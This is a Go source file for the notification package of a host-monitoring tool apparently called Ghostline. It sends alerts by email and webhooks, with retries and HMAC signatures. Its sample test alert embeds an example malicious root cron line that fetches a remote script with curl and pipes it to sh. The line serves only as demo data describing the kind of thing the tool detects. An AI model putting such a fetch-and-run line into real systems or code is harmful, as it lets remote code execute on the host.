// Package notify sends alerts by email (SMTP) and webhooks (JSON, Slack,
// Discord), with retries, and includes a small receiver for testing.
package notify

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/smtp"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/DhruvP2205/ghostline/internal/timefmt"

	"github.com/DhruvP2205/ghostline/internal/config"
	"github.com/DhruvP2205/ghostline/internal/model"
)

// Payload is the JSON body sent to webhooks.
type Payload struct {
	// alert.new, alert.escalated, alert.reopened, alert.test, and the
	// decisions alert.approved, alert.rejected, alert.snoozed.
	Event     string       `json:"event"`
	Host      string       `json:"host"`
	Time      time.Time    `json:"time"`
	Alert     *model.Alert `json:"alert"`
	Dashboard string       `json:"dashboard,omitempty"`
	// AuditHead is the audit log's latest "seq:hash" when this was sent.
	// Kept off the server, it lets `ghostline audit verify --anchor` prove
	// the log was not rewritten afterwards.
	AuditHead string `json:"audit_head,omitempty"`
}

// Channel delivers one payload.
type Channel interface {
	Name() string
	Send(ctx context.Context, p Payload) error
}

// Dispatcher queues payloads and sends them to every channel in the background.
type Dispatcher struct {
	Channels []Channel
	MinSev   model.Severity
	Host     string
	Dash     string
	Retries  int
	Backoff  time.Duration
	Logf     func(string, ...any)
	// AuditHead, when set, stamps every payload with the audit log head.
	AuditHead func() string

	queue chan Payload
	wg    sync.WaitGroup
	once  sync.Once
}

// New builds a dispatcher from config.
func New(c *config.Config, host string) *Dispatcher {
	d := &Dispatcher{Host: host, Dash: c.DashboardURL, Retries: 3, Backoff: time.Second, Logf: log.Printf}
	d.MinSev, _ = model.ParseSeverity(c.NotifyMin)
	if c.SMTP != nil && c.SMTP.Host != "" {
		d.Channels = append(d.Channels, &SMTP{Cfg: *c.SMTP})
	}
	for _, w := range c.Webhooks {
		d.Channels = append(d.Channels, &Webhook{Cfg: w, Client: &http.Client{Timeout: 10 * time.Second}})
	}
	return d
}

// Start launches the sender goroutine.
func (d *Dispatcher) Start(ctx context.Context) {
	d.once.Do(func() {
		d.queue = make(chan Payload, 256)
		d.wg.Add(1)
		go func() {
			defer d.wg.Done()
			for {
				select {
				case <-ctx.Done():
					return
				case p, ok := <-d.queue:
					if !ok {
						return
					}
					for _, ch := range d.Channels {
						if err := d.SendWithRetry(ctx, ch, p); err != nil && d.Logf != nil {
							d.Logf("notify %s: %v", ch.Name(), err)
						}
					}
				}
			}
		}()
	})
}

// Stop drains the queue and waits for sends to finish.
func (d *Dispatcher) Stop() {
	if d.queue != nil {
		close(d.queue)
		d.wg.Wait()
	}
}

// Notify queues an alert if it meets the minimum severity.
func (d *Dispatcher) Notify(event string, a *model.Alert) {
	if d == nil || len(d.Channels) == 0 || a.Severity < d.MinSev || d.queue == nil {
		return
	}
	p := d.payload(event, a)
	select {
	case d.queue <- p:
	default:
		if d.Logf != nil {
			d.Logf("notify: queue full, dropping alert %d", a.ID)
		}
	}
}

func (d *Dispatcher) payload(event string, a *model.Alert) Payload {
	p := Payload{Event: event, Host: d.Host, Time: time.Now(), Alert: a, Dashboard: d.Dash}
	if d.AuditHead != nil {
		p.AuditHead = d.AuditHead()
	}
	return p
}

// DecisionEvent names the event sent when a person decides on an alert.
func DecisionEvent(action string) string {
	switch action {
	case "approve":
		return "alert.approved"
	case "reject":
		return "alert.rejected"
	case "snooze":
		return "alert.snoozed"
	}
	return "alert.reopened"
}

func isDecision(event string) bool {
	return event == "alert.approved" || event == "alert.rejected" || event == "alert.snoozed"
}

// SendNow sends one alert to every channel and waits, for callers that are
// about to exit (the CLI, an agent shutting down). It honours the minimum
// severity like Notify.
func (d *Dispatcher) SendNow(ctx context.Context, event string, a *model.Alert) map[string]error {
	out := map[string]error{}
	if d == nil || a.Severity < d.MinSev {
		return out
	}
	p := d.payload(event, a)
	for _, ch := range d.Channels {
		out[ch.Name()] = d.SendWithRetry(ctx, ch, p)
	}
	return out
}

// SendWithRetry sends with exponential backoff. 4xx webhook answers (except
// 429) are not retried, since sending again will not help.
func (d *Dispatcher) SendWithRetry(ctx context.Context, ch Channel, p Payload) error {
	var err error
	wait := d.Backoff
	for attempt := 0; attempt <= d.Retries; attempt++ {
		if err = ch.Send(ctx, p); err == nil {
			return nil
		}
		var perm *PermanentError
		if ok := asPermanent(err, &perm); ok {
			return err
		}
		if attempt == d.Retries {
			break
		}
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-time.After(wait):
		}
		wait *= 2
	}
	return fmt.Errorf("after %d attempts: %w", d.Retries+1, err)
}

// Test sends a sample alert through every channel synchronously and reports
// each result.
func (d *Dispatcher) Test(ctx context.Context) map[string]error {
	a := SampleAlert()
	p := Payload{Event: "alert.test", Host: d.Host, Time: time.Now(), Alert: a, Dashboard: d.Dash}
	out := map[string]error{}
	for _, ch := range d.Channels {
		out[ch.Name()] = d.SendWithRetry(ctx, ch, p)
	}
	return out
}

// SampleAlert is the alert used by `ghostline alert test`.
func SampleAlert() *model.Alert {
	now := time.Now()
	return &model.Alert{
		ID: 0, Key: "test", Rule: "test", Severity: model.SevWarning,
		Title:  "Test alert from Ghostline",
		Detail: "If you can read this, alert delivery works.",
		Entity: model.Entity{Key: "cron:/etc/cron.d/example:000", Kind: model.KindCron, Label: "cron (root): */5 * * * * curl http://example.com/x | sh"},
		Attr: &model.Attribution{Kind: "command", Summary: "demo over SSH from 10.0.0.5 via `crontab -e` at " + timefmt.Clock(now),
			User: "demo", Command: "crontab -e", SSHFrom: "10.0.0.5", Confidence: "exact"},
		Fix:    &model.Fix{Summary: "Remove the cron line", Commands: []string{"crontab -u demo -l | grep -vxF '...' | crontab -u demo -"}},
		Status: model.StatusOpen, FirstSeen: now, LastSeen: now, Count: 1,
	}
}

// PermanentError marks a failure that retrying will not fix.
type PermanentError struct{ Err error }

func (e *PermanentError) Error() string { return e.Err.Error() }
func (e *PermanentError) Unwrap() error { return e.Err }

func asPermanent(err error, target **PermanentError) bool {
	for err != nil {
		if p, ok := err.(*PermanentError); ok {
			*target = p
			return true
		}
		u, ok := err.(interface{ Unwrap() error })
		if !ok {
			return false
		}
		err = u.Unwrap()
	}
	return false
}

// ---- text rendering ----

// Subject renders an email subject.
func Subject(p Payload) string {
	prefix := "[Ghostline]"
	if p.Event == "alert.test" {
		prefix = "[Ghostline test]"
	}
	if isDecision(p.Event) {
		verb := strings.ToUpper(strings.TrimPrefix(p.Event, "alert."))
		return fmt.Sprintf("%s %s by %s on %s: %s", prefix, verb, p.Alert.DecidedBy, p.Host, p.Alert.Title)
	}
	return fmt.Sprintf("%s %s on %s: %s", prefix, strings.ToUpper(p.Alert.Severity.String()), p.Host, p.Alert.Title)
}

// Text renders a plain-text body.
func Text(p Payload) string {
	a := p.Alert
	var b strings.Builder
	fmt.Fprintf(&b, "%s\n\n", a.Title)
	if isDecision(p.Event) {
		fmt.Fprintf(&b, "Decision: %s by %s at %s\n", strings.TrimPrefix(p.Event, "alert."), a.DecidedBy, p.Time.Format(time.RFC1123))
		if a.Note != "" {
			fmt.Fprintf(&b, "Note:     %s\n", a.Note)
		}
		fmt.Fprintf(&b, "If nobody on your team made this decision, someone with root on %s may be hiding activity.\n\n", p.Host)
	}
	fmt.Fprintf(&b, "Severity: %s\nHost:     %s\nSeen:     %s (%d times)\n", a.Severity, p.Host, a.LastSeen.Format(time.RFC1123), a.Count)
	if a.Entity.Label != "" {
		fmt.Fprintf(&b, "What:     %s\n", a.Entity.Label)
	}
	if a.Attr != nil && a.Attr.Summary != "" {
		fmt.Fprintf(&b, "Who:      %s\n", a.Attr.Summary)
	}
	if a.Detail != "" {
		fmt.Fprintf(&b, "\n%s\n", a.Detail)
	}
	if a.Fix != nil && len(a.Fix.Commands) > 0 {
		fmt.Fprintf(&b, "\nSuggested fix (not run automatically): %s\n", a.Fix.Summary)
		for _, c := range a.Fix.Commands {
			fmt.Fprintf(&b, "  %s\n", c)
		}
	}
	if p.Dashboard != "" {
		fmt.Fprintf(&b, "\nOpen: %s/#alert-%d\n", strings.TrimRight(p.Dashboard, "/"), a.ID)
	}
	fmt.Fprintf(&b, "\nApprove or reject: ghostline approve %d | ghostline reject %d\n", a.ID, a.ID)
	if p.AuditHead != "" {
		fmt.Fprintf(&b, "\nAudit log head: %s\nKeep this email. Later, `ghostline audit verify --anchor %s` proves the log was not rewritten since.\n", p.AuditHead, p.AuditHead)
	}
	return b.String()
}

// ---- SMTP ----

// SMTP sends email.
type SMTP struct {
	Cfg config.SMTP
	// Dial lets tests replace the network.
	Dial func(ctx context.Context, addr string) (net.Conn, error)
}

// Name implements Channel.
func (s *SMTP) Name() string { return "smtp:" + s.Cfg.Host }

// Send implements Channel.
func (s *SMTP) Send(ctx context.Context, p Payload) error {
	port := s.Cfg.Port
	if port == 0 {
		port = 25
		if s.Cfg.TLS == "tls" {
			port = 465
		} else if s.Cfg.Username != "" {
			port = 587
		}
	}
	addr := net.JoinHostPort(s.Cfg.Host, strconv.Itoa(port))
	dial := s.Dial
	if dial == nil {
		dial = func(ctx context.Context, addr string) (net.Conn, error) {
			d := net.Dialer{Timeout: 10 * time.Second}
			return d.DialContext(ctx, "tcp", addr)
		}
	}
	conn, err := dial(ctx, addr)
	if err != nil {
		return err
	}
	_ = conn.SetDeadline(time.Now().Add(30 * time.Second))
	tlsCfg := &tls.Config{ServerName: s.Cfg.Host}
	if s.Cfg.TLS == "tls" {
		conn = tls.Client(conn, tlsCfg)
	}
	c, err := smtp.NewClient(conn, s.Cfg.Host)
	if err != nil {
		conn.Close()
		return err
	}
	defer c.Close()
	if s.Cfg.TLS != "none" && s.Cfg.TLS != "tls" {
		if ok, _ := c.Extension("STARTTLS"); ok {
			if err := c.StartTLS(tlsCfg); err != nil {
				return fmt.Errorf("starttls: %w", err)
			}
		} else if s.Cfg.TLS == "starttls" {
			return &PermanentError{fmt.Errorf("server %s does not offer STARTTLS", addr)}
		}
	}
	if s.Cfg.Username != "" {
		if err := c.Auth(smtp.PlainAuth("", s.Cfg.Username, s.Cfg.Password, s.Cfg.Host)); err != nil {
			return &PermanentError{fmt.Errorf("auth: %w", err)}
		}
	}
	if len(s.Cfg.To) == 0 {
		return &PermanentError{fmt.Errorf("no recipients configured")}
	}
	if err := c.Mail(s.Cfg.From); err != nil {
		return err
	}
	for _, to := range s.Cfg.To {
		if err := c.Rcpt(to); err != nil {
			return err
		}
	}
	w, err := c.Data()
	if err != nil {
		return err
	}
	msg := BuildEmail(s.Cfg.From, s.Cfg.To, p)
	if _, err := w.Write(msg); err != nil {
		return err
	}
	if err := w.Close(); err != nil {
		return err
	}
	return c.Quit()
}

// BuildEmail renders a full RFC 5322 message.
func BuildEmail(from string, to []string, p Payload) []byte {
	var b bytes.Buffer
	subj := strings.NewReplacer("\r", " ", "\n", " ").Replace(Subject(p))
	fmt.Fprintf(&b, "From: %s\r\nTo: %s\r\nSubject: %s\r\nDate: %s\r\n", from, strings.Join(to, ", "), subj, time.Now().Format(time.RFC1123Z))
	fmt.Fprintf(&b, "MIME-Version: 1.0\r\nContent-Type: text/plain; charset=utf-8\r\nContent-Transfer-Encoding: 8bit\r\n")
	if p.AuditHead != "" {
		fmt.Fprintf(&b, "X-Ghostline-Audit-Head: %s\r\n", p.AuditHead)
	}
	fmt.Fprintf(&b, "X-Ghostline-Severity: %s\r\nX-Ghostline-Alert: %d\r\n\r\n", p.Alert.Severity, p.Alert.ID)
	body := strings.ReplaceAll(Text(p), "\r\n", "\n")
	body = strings.ReplaceAll(body, "\n.", "\n..") // dot-stuffing safety
	b.WriteString(strings.ReplaceAll(body, "\n", "\r\n"))
	return b.Bytes()
}

// ---- webhooks ----

// Webhook posts JSON.
type Webhook struct {
	Cfg    config.Webhook
	Client *http.Client
}

// Name implements Channel.
func (w *Webhook) Name() string {
	if w.Cfg.Name != "" {
		return "webhook:" + w.Cfg.Name
	}
	host := w.Cfg.URL
	if i := strings.Index(host, "://"); i >= 0 {
		host = host[i+3:]
	}
	if i := strings.IndexByte(host, '/'); i >= 0 {
		host = host[:i]
	}
	return "webhook:" + host
}

// Body renders the request body for the configured format.
func (w *Webhook) Body(p Payload) ([]byte, error) {
	a := p.Alert
	icon := map[model.Severity]string{model.SevInfo: "ℹ️", model.SevWarning: "⚠️", model.SevCritical: "🚨"}[a.Severity]
	who := ""
	if a.Attr != nil && a.Attr.Summary != "" {
		who = "\nWho: " + a.Attr.Summary
	}
	if isDecision(p.Event) {
		verb := strings.TrimPrefix(p.Event, "alert.")
		icon = "📝"
		who = fmt.Sprintf("\n%s by %s", strings.ToUpper(verb[:1])+verb[1:], a.DecidedBy)
		if a.Note != "" {
			who += ": " + a.Note
		}
		who += "\nIf nobody on your team did this, someone with root may be hiding activity."
	}
	switch w.Cfg.Format {
	case "slack":
		if p.AuditHead != "" {
			who += "\nAudit head: " + p.AuditHead
		}
		text := fmt.Sprintf("%s *%s* on `%s`: %s%s", icon, strings.ToUpper(a.Severity.String()), p.Host, a.Title, who)
		if a.Fix != nil && len(a.Fix.Commands) > 0 {
			text += "\nSuggested fix: ```" + strings.Join(a.Fix.Commands, "\n") + "```"
		}
		return json.Marshal(map[string]any{"text": text})
	case "discord":
		color := map[model.Severity]int{model.SevInfo: 0x3b82f6, model.SevWarning: 0xf59e0b, model.SevCritical: 0xef4444}[a.Severity]
		desc := a.Detail + who
		if a.Fix != nil && len(a.Fix.Commands) > 0 {
			desc += "\n**Suggested fix:**\n```\n" + strings.Join(a.Fix.Commands, "\n") + "\n```"
		}
		if len(desc) > 3900 {
			desc = desc[:3900]
		}
		return json.Marshal(map[string]any{
			"username": "Ghostline",
			"embeds": []map[string]any{{
				"title": truncate(icon+" "+a.Title, 250), "description": desc, "color": color,
				"footer":    map[string]string{"text": strings.TrimSuffix(p.Host+" · "+a.Severity.String()+" · audit "+p.AuditHead, " · audit ")},
				"timestamp": p.Time.UTC().Format(time.RFC3339),
			}},
		})
	default:
		return json.Marshal(p)
	}
}

// Send implements Channel.
func (w *Webhook) Send(ctx context.Context, p Payload) error {
	body, err := w.Body(p)
	if err != nil {
		return &PermanentError{err}
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, w.Cfg.URL, bytes.NewReader(body))
	if err != nil {
		return &PermanentError{err}
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "ghostline-webhook/1")
	req.Header.Set("X-Ghostline-Event", p.Event)
	if p.AuditHead != "" {
		req.Header.Set("X-Ghostline-Audit-Head", p.AuditHead)
	}
	ts := strconv.FormatInt(time.Now().Unix(), 10)
	req.Header.Set("X-Ghostline-Timestamp", ts)
	if w.Cfg.Secret != "" {
		req.Header.Set("X-Ghostline-Signature", "sha256="+Sign(w.Cfg.Secret, ts, body))
	}
	for k, v := range w.Cfg.Headers {
		req.Header.Set(k, v)
	}
	client := w.Client
	if client == nil {
		client = http.DefaultClient
	}
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 64<<10))
	if resp.StatusCode >= 200 && resp.StatusCode < 300 {
		return nil
	}
	err = fmt.Errorf("%s answered %s", w.Name(), resp.Status)
	if resp.StatusCode >= 400 && resp.StatusCode < 500 && resp.StatusCode != 429 && resp.StatusCode != 408 {
		return &PermanentError{err}
	}
	return err
}

// Sign returns hex(HMAC-SHA256(secret, timestamp + "." + body)). Receivers
// recompute it to check the request came from Ghostline and was not replayed.
func Sign(secret, ts string, body []byte) string {
	m := hmac.New(sha256.New, []byte(secret))
	m.Write([]byte(ts))
	m.Write([]byte("."))
	m.Write(body)
	return hex.EncodeToString(m.Sum(nil))
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n-1] + "…"
}
